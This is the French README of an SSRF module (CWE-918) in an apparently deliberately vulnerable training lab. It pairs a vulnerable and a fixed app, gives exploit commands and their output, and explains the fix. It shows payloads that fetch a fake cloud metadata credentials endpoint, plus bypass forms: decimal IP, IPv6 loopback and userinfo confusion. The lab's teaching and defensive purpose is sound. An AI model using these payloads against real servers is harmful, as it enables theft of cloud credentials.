# A10 — Falsification de requête côté serveur (SSRF)

> **[CWE-918](https://cwe.mitre.org/data/definitions/918.html) Server-Side Request Forgery**
>
> Version vulnérable : `http://127.0.0.1:5000/a10/vuln/` · version corrigée : `http://127.0.0.1:5000/a10/fixed/`
> Write-up détaillé : [`docs/writeups/a10.md`](../docs/writeups/a10.md)

## Principe

La fonctionnalité « aperçu d'URL » télécharge **n'importe quelle URL** fournie par l'utilisateur.
Le serveur devient un relais : il peut joindre des services internes que l'attaquant ne voit pas
(ici un faux service de métadonnées cloud sur `127.0.0.1:8169`, jamais publié hors du conteneur),
qui renvoie des identifiants — fictifs dans ce lab.

## Scénario d'attaque pas à pas

1. L'attaquant soumet `http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/lab-role`.
2. Le serveur va chercher l'URL lui-même et renvoie les identifiants fictifs du rôle.
3. Sur la version corrigée, il tente des contournements classiques : IP décimale
   (`http://2130706433:8169`), IPv6 (`http://[::1]:8169`), confusion `example.com@127.0.0.1`.

```bash
python -m a10_ssrf.exploit --target http://127.0.0.1:5000/a10/vuln
python -m redteam ssrf-probe --url http://127.0.0.1:5000/a10/vuln/fetch --param url
```

## Preuve

Sortie réelle de l'exploit sur la **version vulnérable** (code de sortie `0`) :

```text
[A10] cible : http://127.0.0.1:5000/a10/vuln
  - /fetch?url=http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/lab-role -> HTTP 200
==> EXPLOIT RÉUSSI — cible vulnérable
  * Service interne lu via SSRF (http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/lab-role) : identifiants fictifs exfiltrés (CWE-918)
```

Même exploit sur la **version corrigée** (code de sortie `2`) :

```text
[A10] cible : http://127.0.0.1:5000/a10/fixed
  - /fetch?url=http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/lab-role -> HTTP 403
  - /fetch?url=http://2130706433:8169/latest/meta-data/iam/security-credentials/lab-role -> HTTP 403
  - /fetch?url=http://[::1]:8169/latest/meta-data/iam/security-credentials/lab-role -> HTTP 403
  - /fetch?url=http://example.com@127.0.0.1:8169/latest/meta-data/iam/security-credentials/lab-role -> HTTP 403
==> EXPLOIT BLOQUÉ
```

Ces deux résultats sont vérifiés automatiquement à chaque push par
[`tests/test_exploits.py`](../tests/test_exploits.py).

## Correctif

Validation en profondeur avant toute requête sortante ([`fixed_app.py`](fixed_app.py)) :

1. schéma limité à `http`/`https` ;
2. hôte dans une **liste blanche** (`example.com`) ;
3. **toutes** les adresses résolues doivent être publiques (`ipaddress.is_global`) : boucle locale,
   plages privées, link-local (`169.254.169.254`), réservées et multicast sont refusées ;
4. pas de suivi des redirections, taille et durée de réponse bornées ;
5. événement `ssrf_blocked` pour chaque refus, `outbound_request` pour chaque requête sortante
   (la version vulnérable émet aussi `outbound_request`, comme le ferait un proxy de sortie, ce
   qui permet à la règle SSRF du collecteur de détecter l'attaque).

## Ce qui reste à faire en production

- Se protéger du **DNS rebinding** : réutiliser l'adresse IP validée pour la connexion (résolution unique) ou passer par un proxy de sortie filtrant.
- Segmentation réseau : le serveur applicatif ne doit pas pouvoir joindre les services d'administration ; IMDSv2 sur AWS.
- Ne renvoyer à l'utilisateur que les données nécessaires (pas la réponse brute).

## Fichiers

| Fichier | Rôle |
|---|---|
| [`vuln_app.py`](vuln_app.py) | application vulnérable (ne jamais réutiliser) |
| [`fixed_app.py`](fixed_app.py) | application corrigée (n'importe jamais le code vulnérable) |
| [`exploit.py`](exploit.py) | exploit reproductible : `0` = vulnérable, `2` = bloqué, `3` = cible refusée |
